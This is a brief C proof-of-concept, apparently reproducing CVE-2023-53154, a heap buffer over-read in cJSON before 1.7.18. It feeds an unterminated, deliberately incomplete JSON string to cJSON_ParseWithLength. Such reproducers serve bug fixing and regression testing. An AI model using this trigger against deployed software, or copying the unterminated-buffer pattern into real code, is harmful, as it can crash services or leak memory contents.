/* CVE-2023-53154: heap buffer over-read in parse_string before 1.7.18,
 * triggered by cJSON_ParseWithLength with no trailing NUL. */
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include "cJSON.h"
int main(void) {
    const char *s = "{\"1\":1,";       /* 의도적으로 미완성 */
    size_t n = strlen(s);
    /* 정확히 n바이트만 담긴 버퍼 (NUL 종료 없음) */
    char *buf = (char*)malloc(n);
    memcpy(buf, s, n);
    cJSON *j = cJSON_ParseWithLength(buf, n);
    printf("parsed: %p\n", (void*)j);
    cJSON_Delete(j);
    free(buf);
    return 0;
}
